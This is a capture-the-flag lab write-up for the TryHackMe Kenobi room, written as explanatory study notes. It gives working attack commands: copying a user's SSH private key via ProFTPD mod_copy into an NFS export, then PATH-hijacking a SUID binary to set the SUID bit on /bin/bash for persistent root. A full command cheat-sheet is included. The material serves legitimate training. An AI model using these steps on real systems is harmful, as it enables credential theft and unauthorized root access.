# TryHackMe — Kenobi Room: Study Notes (with Explanations)

**Target:** `10.48.164.86` (lab IP, varies per instance)
**Difficulty:** Easy
**Flags:** `user.txt`, `root.txt`

---

## 1. Methodology Overview

```
Network Scanning (nmap)
        |
        v
Enumerate SMB / NFS / FTP
        |
        v
Identify ProFTPD + mod_copy
        |
        v
Copy kenobi's SSH private key via FTP (SITE CPFR / SITE CPTO)
        |
        v
Retrieve the key via the NFS-mounted /var share
        |
        v
SSH in as kenobi -> read user.txt
        |
        v
Find SUID binary (/usr/bin/menu)
        |
        v
PATH hijack the "curl" call inside menu
        |
        v
Root shell -> read root.txt
```

**Why this order?** Each service leaks just enough information to unlock the next one: SMB leaks a hint file, NFS gives us a *write-accessible* delivery point, and FTP's `mod_copy` bug lets us *place a file* (the SSH key) exactly where NFS can pick it up. None of these three services is independently exploitable to full access — it's the combination that matters.

---

## 2. Network Scanning

Full TCP port sweep, then a targeted service/script scan:

```bash
nmap -p- $ip
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount $ip
```

**Why `-p-` first?** Default nmap only scans the top 1000 ports. `-p-` scans all 65535, so nothing is missed (NFS/RPC often sit on random high ports, visible in the scan as `34029/tcp open unknown` etc.).

**Why target port 111 with NFS scripts?** Port 111 is `rpcbind`, which doesn't do file serving itself — it tells clients which port actual NFS services are running on. The `nfs-showmount` script asks it directly "what's exported and to whom?", which is faster than mounting blindly.

**Open ports found:**

| Port  | Service      |
|-------|--------------|
| 21    | FTP (ProFTPD 1.3.5) |
| 22    | SSH          |
| 80    | HTTP         |
| 111   | rpcbind      |
| 139/445 | SMB (netbios-ssn / microsoft-ds) |
| 2049  | NFS          |
| high ports | RPC-assigned (mountd, etc.) |

The `nfs-showmount` script revealed `/var` exported with no apparent host restriction (`*`). **Why this matters:** `*` means *any* client IP is allowed to mount it — there's no allow-list limiting access to trusted hosts, so our attack box can mount it too.

---

## 3. SMB Enumeration

SMB config (`smb.conf`) showed an **anonymous share**:

```ini
[anonymous]
   path = /home/kenobi/share
   browseable = yes
   read only = yes
   guest ok = yes
```

**Why this config is significant:** `guest ok = yes` means no username/password is required at all. `browseable = yes` means it shows up in share listings instead of being hidden. Combined, anyone on the network can casually discover and read this share's contents — intentional or not, it's an open door into the box's filesystem.

Enumerate and connect:

```bash
smbclient -L //$ip
smbclient //$ip/anonymous
ls
get log.txt
```

**Why `-L` first?** It just *lists* available shares without connecting to one — useful recon before deciding which share to dive into. Once we know `anonymous` exists, we connect to it directly and pull files with `get`.

A `log.txt` retrieved from this share hinted at the `id_rsa` key location and that the FTP service was ProFTPD — pointing toward the next step. **Why this matters:** this single log file effectively tells the attacker *where* the valuable SSH key lives and *which* FTP software is running — removing the need for blind guessing later.

---

## 4. NFS Enumeration & Mounting

```bash
mkdir /mnt/kenobiNFS
sudo mount $ip:/var /mnt/kenobiNFS/
ls -la /mnt/kenobiNFS/
```

**Why mount instead of just browsing?** NFS doesn't have an interactive client like `smbclient` — mounting is the normal way to interact with it; once mounted, the remote `/var` directory behaves exactly like a local folder.

Key idea: **whatever lands inside the server's `/var` becomes visible through this mount**, since `/var` is the exported path. This is the critical insight that makes the next step (FTP file copy) useful — it gives us a *read* channel into a directory that the FTP exploit can *write* to.

---

## 5. FTP / ProFTPD — mod_copy Abuse

Banner grab:

```bash
nc $ip 21
# 220 ProFTPD 1.3.5 Server (ProFTPD Default Installation)
```

**Why grab the banner?** The version string (`1.3.5`) is what lets us search for known vulnerabilities for *this specific* release, rather than guessing blindly.

ProFTPD 1.3.5's `mod_copy` module exposes two FTP commands that can copy files **without needing normal file-transfer authentication**:

- `SITE CPFR <source>` — Copy From
- `SITE CPTO <destination>` — Copy To

**Why this is a vulnerability:** Normally, copying a file off a server requires valid credentials and read permission checks tied to a logged-in FTP session. `mod_copy`'s `SITE CPFR`/`CPTO` commands let an *unauthenticated or low-privilege* FTP session instruct the server itself to copy a file from one path to another, server-side — bypassing the usual transfer-based access control entirely.

Attack chain:

```
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```

**Why these specific paths?** `CPFR` points at kenobi's private SSH key (found earlier via the SMB log hint). `CPTO` places the copy inside `/var/tmp/` — which lands inside the `/var` directory we already know is NFS-exported and mountable. This copies the key out of the user's restricted home directory into a location our attack box can actually read.

> **Note:** a matching software version is not proof of exploitability — the module, its configuration, and permissions all have to line up.

---

## 6. Retrieving the Key & Logging In

```bash
ls -la /mnt/kenobiNFS/tmp
# id_rsa owned by ubuntu:ubuntu, mode 644

ssh -i /mnt/kenobiNFS/tmp/id_rsa kenobi@$ip
```

**Why does this work even though the key file is owned by `ubuntu`, not us?** Mode `644` means world-readable — anyone (any UID) can read the file's contents, even though only the owner can write to it. Since SSH just needs to *read* the private key to use it, ownership doesn't block us here.

Once logged in:

```bash
whoami
cat user.txt
# d0b0f3f53b6caa532a83915e19224899   (example flag format)
```

**Why `whoami` first?** A quick sanity check that the SSH key actually authenticated us as the intended user before trying to read flag files.

---

## 7. Privilege Escalation Enumeration

Search for SUID binaries:

```bash
find / -perm -u=s -type f 2>/dev/null
```

**Why search for SUID specifically?** A SUID (Set User ID) binary runs with the *file owner's* privileges, not the calling user's. If a program is owned by `root` and has the SUID bit set, running it as a normal user can let that user's actions happen *as root* — making such binaries a classic place to look for privilege-escalation bugs. `2>/dev/null` just hides "permission denied" noise from directories we can't traverse.

Standout result — **not a normal system binary**:

```
-rwsr-xr-x 1 root root 8880 Sep  4  2019 /usr/bin/menu
```

**Why this one stands out:** the `s` in `rws` confirms SUID is set, the owner is `root`, and `menu` isn't a standard Linux utility — custom root-owned SUID binaries are exactly the kind of thing worth reverse-engineering.

Running it shows a simple menu:

```
1. status check
2. kernel version
3. ifconfig
```

Option 1 ("status check") performs an HTTP request behavior. Inspecting the binary's embedded strings shows why:

```bash
strings /usr/bin/menu | grep curl
# curl -I localhost
```

**Why `strings`?** Compiled binaries still contain readable text fragments for things like command names, file paths, and format strings. Grepping these out without needing to fully reverse-engineer the binary is a fast way to guess its internal behavior.

**The vulnerability:** the SUID program calls `curl` by *name*, not by full path (`/usr/bin/curl`). Since the binary runs with root's effective privileges, whichever `curl` the shell resolves first via `$PATH` gets executed as root. **Why this is exploitable:** the program trusts the environment (`$PATH`) to decide which actual file "curl" refers to, instead of hardcoding a trusted absolute path — so whoever controls `$PATH` controls which program root ends up running.

---

## 8. PATH Hijacking Exploit

Check current PATH resolution order:

```bash
echo $PATH
# /home/kenobi/bin:/home/kenobi/.local/bin:/usr/local/sbin:...
```

**Why check `$PATH` first?** We need to know the *search order* — the shell checks each directory left to right and stops at the first match. If we can place our own `curl` in a directory that's searched *before* the real `/usr/bin/curl`, ours wins.

`/home/kenobi/bin` is first in `$PATH` but doesn't exist yet — and kenobi has permission to create it. **Why this matters:** the directory being first in the search order AND writable by us is exactly the precondition needed for PATH hijacking to work.

```bash
mkdir /home/kenobi/bin
cp /bin/sh /home/kenobi/bin/curl
chmod +x /home/kenobi/bin/curl
export PATH=/home/kenobi/bin:$PATH
command -v curl
# /home/kenobi/bin/curl   <- confirms resolution order
```

**Why each step:**
- `mkdir` creates the missing directory so it actually exists to be searched.
- `cp /bin/sh ... curl` places a real, working executable (a copy of the shell) *named* `curl` — not just text, so it can actually be executed.
- `chmod +x` ensures the execute permission bit is set; without it the file can't be run even if it's a valid binary.
- `export PATH=...` re-orders the *current shell's* search path so our directory is checked first (this doesn't require root — any user can change their own `$PATH`).
- `command -v curl` double-checks which `curl` the shell will actually invoke, before testing it against the SUID binary — confirming the hijack is set up correctly ahead of time.

Re-run the SUID binary:

```bash
/usr/bin/menu
# choose option 1 (status check)
```

**Why this triggers the exploit:** `menu` runs as root (because of SUID) and internally calls `curl -I localhost` without a full path — so it inherits *our* modified `$PATH` and ends up running our fake `curl` (a copy of the shell) with root's effective privileges.

### Troubleshooting note (from this session)
An early attempt used `/tmp/curl` containing the **text** `/bin/sh` (via `echo /bin/sh > curl`) rather than a copy of the shell binary. **Why this failed:** that file is just a line of text, not a compiled executable or a valid script — it's missing a `#!/bin/sh` shebang line, so the kernel has no idea how to "run" it; it fails with errors like `command not found`.

A first working attempt (copying `/bin/sh` to `curl`) still only printed:
```
curl: 0: Can't open localhost
```
**Why this error appears, and why it's actually a good sign:** `menu` invokes our fake `curl` with curl-style arguments (`-I localhost`). But our fake `curl` is really just `/bin/sh`, and a shell interprets `-I` and `localhost` as *shell* arguments, not curl flags — producing this specific error. The error confirms our substitute file *was* executed by `menu` (i.e., the hijack worked structurally); it's not proof of what privilege it ran with, which is why we check further.

```bash
whoami
id
# uid=0(root) confirms success
```

### Why `whoami` still showed `kenobi` after running `menu`
Even when the fake `curl` executes successfully, it runs **once, inside the `menu` process**, then exits — control returns straight back to your normal, unprivileged shell. **Why:** the elevated privilege only exists for the lifetime of that one subprocess; once it exits, you're back to your regular, non-root shell session with no lasting change. So checking `whoami` *after* `menu` finishes will still show `kenobi`, even though the hijack itself worked.

### Getting a persistent root shell
Instead of copying `/bin/sh` directly (which only gives a brief, one-shot root execution), write a **script** as the fake `curl` that leaves something *persistent* behind — e.g. sets the SUID bit on `/bin/bash`:

```bash
cat > /home/kenobi/bin/curl << 'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF

chmod +x /home/kenobi/bin/curl
export PATH=/home/kenobi/bin:$PATH

/usr/bin/menu
# choose option 1 (status check) to trigger it
```

**Why this approach works better:**
- The `#!/bin/bash` shebang makes this a proper script, executed by bash rather than relying on raw binary behavior.
- `chmod +s /bin/bash` runs *while we have root's effective privileges* (because `menu` launched this script as root), permanently setting the SUID bit on the system's `/bin/bash` binary.
- Unlike the one-shot `curl` copy, this change *survives* after `menu` exits — `/bin/bash` itself is now a SUID-root binary that any user can invoke, any time, from then on.

Back in your normal shell, run the now-SUID `bash` with `-p` (preserves privileges instead of dropping them):

```bash
bash -p
whoami
id
# euid=0(root) confirms a working root shell
```

**Why `-p` is required:** modern `bash` normally *drops* elevated privileges automatically when started by a non-root real UID, for safety reasons (to avoid exactly this kind of accidental privilege leak). The `-p` flag explicitly tells bash "no, keep the effective UID you were launched with" — letting us actually use the SUID bit instead of having bash silently neutralize it.

---

## 9. Reading root.txt

```bash
cat /root/root.txt
```

**Why this now works:** once inside the `bash -p` shell, the *effective* UID is `0` (root), even though the *real* UID is still kenobi's. File permission checks for reading go by effective UID, so `/root/root.txt` — normally only readable by root — is now accessible.

---

## 10. Key Linux / Security Concepts Reinforced

| Concept | Takeaway | Why it matters |
|---|---|---|
| **SMB anonymous shares** | `guest ok = yes` + `read only = yes` can still leak sensitive reconnaissance data (e.g. log files). | "Read only" limits write access, not what sensitive info can be *read* and leveraged. |
| **NFS exports** | An export of a directory like `/var` exposes *everything* written under it on the server, including attacker-placed files. | A broad export path combined with a write primitive elsewhere becomes a delivery channel. |
| **FTP mod_copy (CVE-relevant pattern)** | `SITE CPFR` / `SITE CPTO` can copy arbitrary files server-side, bypassing normal download/upload auth if misconfigured. | File operations that skip normal auth checks are a common class of real-world vuln. |
| **PATH resolution** | Shell searches `$PATH` directories left-to-right; whichever matching filename is found *first* wins. | Any user-writable + early directory in PATH is a potential hijack point. |
| **SUID binaries calling unqualified commands** | Calling `curl` instead of `/usr/bin/curl` inside a SUID-root program is a classic PATH-hijack vector. | Always use absolute paths for privileged programs calling external tools. |
| **Verifying privilege escalation** | Always confirm with `id` / `whoami` — a program running or erroring is not proof of elevated access. | Errors can be misleading; only effective UID confirms real privilege. |
| **Shebang requirement** | A file must start with `#!/path/to/interpreter` to be treated as an executable script; plain text is not automatically "run" as a script. | Explains why the first `echo /bin/sh > curl` attempt silently failed. |
| **Effective vs. real UID** | `bash -p` preserves the elevated *effective* UID instead of dropping it, unlike a normal bash login shell. | This is *why* the one-shot curl trick didn't persist, but the SUID-bash trick does. |

---

## 11. Commands Reference Cheat-Sheet

```bash
# --- Recon ---
nmap -p- $ip                                              # full port sweep
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount $ip  # enumerate NFS exports via rpcbind
smbclient -L //$ip                                        # list SMB shares
smbclient //$ip/anonymous                                 # connect to the open share
# ls / get log.txt inside the smbclient session

# --- NFS ---
mkdir /mnt/kenobiNFS
mount $ip:/var /mnt/kenobiNFS/      # mount the exported /var directory locally

# --- FTP banner + mod_copy exploit ---
nc $ip 21                                   # grab ProFTPD version banner
SITE CPFR /home/kenobi/.ssh/id_rsa          # mark the source file to copy
SITE CPTO /var/tmp/id_rsa                   # copy it into the NFS-exported path

# --- SSH in as kenobi ---
ssh -i /mnt/kenobiNFS/tmp/id_rsa kenobi@$ip

# --- PrivEsc enumeration ---
find / -perm -u=s -type f 2>/dev/null       # find SUID binaries
strings /usr/bin/menu | grep curl           # find the unqualified "curl" call

# --- PATH hijack setup ---
mkdir /home/kenobi/bin
cp /bin/sh /home/kenobi/bin/curl
chmod +x /home/kenobi/bin/curl
export PATH=/home/kenobi/bin:$PATH
/usr/bin/menu   # choose option 1 -> one-shot root execution, but doesn't persist
id              # still shows kenobi afterward -- this is expected, see notes above

# --- Persistent root shell ---
cat > /home/kenobi/bin/curl << 'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x /home/kenobi/bin/curl
export PATH=/home/kenobi/bin:$PATH
/usr/bin/menu   # choose option 1 to trigger -- sets SUID bit on /bin/bash as root
bash -p         # drop into a root shell, preserving effective UID
id              # confirm euid=0
cat /root/root.txt
```

---

*Practice these techniques only in authorized lab environments such as TryHackMe.*
